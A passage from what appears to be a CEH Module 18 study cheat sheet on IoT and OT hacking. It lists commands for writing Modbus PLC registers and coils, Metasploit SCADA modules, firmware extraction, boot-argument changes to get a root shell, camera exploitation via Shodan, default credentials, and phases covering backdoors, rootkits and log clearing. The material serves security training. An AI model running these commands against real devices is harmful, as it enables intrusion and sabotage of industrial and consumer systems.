modbus read [Target IP] %MW100 10                 # Read registers
modbus write [Target IP] %MW100 2 2 2 2 2 2 2 2   # Write registers
modbus read [Target IP] 101 10                    # Read coils
modbus write [Target IP] 101 1 1 1 1 1 1 1 1 1 1  # Write coils
```

### Metasploit (Modbus)
```
auxiliary/scanner/scada/modbus_findunitid         # Scan Modbus slaves
auxiliary/scanner/scada/modbusclient              # Read/write registers/coils
```

### Firmware Analysis
```
file [*.bin]
strings -n 10 xyz.bin > strings.out
hexdump -C -n 512 xyz.bin > hexdump.out
binwalk xyz.bin
dd if=xyz.bin bs=1 skip=922460 count=2522318 of=xyz.squashfs
```

### Interface Identification (EXPLIoT / BUS Auditor)
```
run busauditor.generic.uartscan -v 3.3 -p /dev/ttyACM0 -s 0 -e 1
run busauditor.generic.jtagscan -v 3.3 -p /dev/ttyACM0 -s 0 -e 10
run busauditor.generic.i2scan -v 3.3 -p /dev/ttyACM0 -s 0 -e 10
```

### NAND Glitching
```
minicom -D /dev/ttyUSB0 -w -C D-link_startup.txt   # Reconnaissance
setenv bootargs 'noinitrd console=ttyAM0,115200 rootfstype=ubifs ubi.mtd=5 root=ubi0:rootfs rw gpmi init=/bin/sh'
nand read ${loadaddr} app-kernel 0x00400000 && bootm ${loadaddr}
```

### CamOver (Camera Exploitation)
```
camover -a [Camera IP Address]
camover -t --shodan [Shodan API Key]
```

---

## 33. COMPLETE IOT/OT HACKING METHODOLOGY SUMMARY

### IoT Methodology Summary

| Phase | Technique | Tools | Key Steps/Commands |
|-------|-----------|-------|-------------------|
| **Information Gathering** | Shodan/Censys/FOFA search, MultiPing, FCC ID, sniffing | Shodan, Censys, FOFA, MultiPing, FCC ID Search, Wireshark, Cascoda, Suphacap | `port:502`, `perl iotScanner.pl`, `nmap -p 80,81,8080,8081` |
| **Vulnerability Scanning** | Default credential scan, fuzzing, Nmap, spectrum analysis | IoTSeeker, Genzai, Nmap, beSTORM, Gqrx, ONEKEY, URH | `./genzai [host] -save scan.json`, `nmap -sSU -p0-65535` |
| **Launch Attacks** | Rolling code, BlueBorne, jamming, replay, side-channel, UART/JTAG/I2C/SPI, NAND glitching, CamOver | RFCrack, HackRF One, RTL-SDR, GNU Radio, ChipWhisperer, BUS Auditor, CamOver | `python RFCrack.py -r -M MOD_2FSK -F 314350000`, `hackrf_transfer -t` |
| **Gain Remote Access** | Telnet, default credentials, brute force | Shodan, Censys, Telnet | Default creds: root/root, system/system |
| **Maintain Access** | Firmware modification, rootkits, backdoors | Firmware Mod Kit, Firmwalker, QEMU, binwalk | `binwalk xyz.bin`, `qemu-mipsel -L [prefix] [binary]` |

### OT Methodology Summary

| Phase | Technique | Tools | Key Steps/Commands |
|-------|-----------|-------|-------------------|
| **Information Gathering** | Shodan SCADA ports, CIRT.net default passwords, Kamerka-GUI | Shodan, CIRT.net, Kamerka-GUI, Nmap | `port:502`, `nmap -Pn -sT -p 102 --script=s7-info` |
| **Vulnerability Scanning** | Nessus SCADA plugins, Skybox, Fuzzowski, SmartRF | Nessus, Skybox, Fuzzowski, Microsoft Defender for IoT | Nessus policy → port range 0-1000 → SCADA plugins |
| **Launch Attacks** | HMI attacks, side-channel, PLC rootkit, Evil PLC, RF remote, Modbus manipulation | Metasploit, modbus-cli, GDB, OpenOCD, Binwalk, Ghidra, IDA Pro | `modbus read [IP] %MW100 10`, `modbus write [IP] %MW100 2...` |
| **Gain Remote Access** | DNP3 port 20000, default passwords, brute force | Shodan, DNP3 | Brute force DNP3 login |
| **Maintain Access** | Clear logs, firmware modification, rootkits | Firmware Mod Kit, rootkits | Modify PLC firmware |

---

*End of Cheat Sheet — CEH Module 18: IoT and OT Hacking*
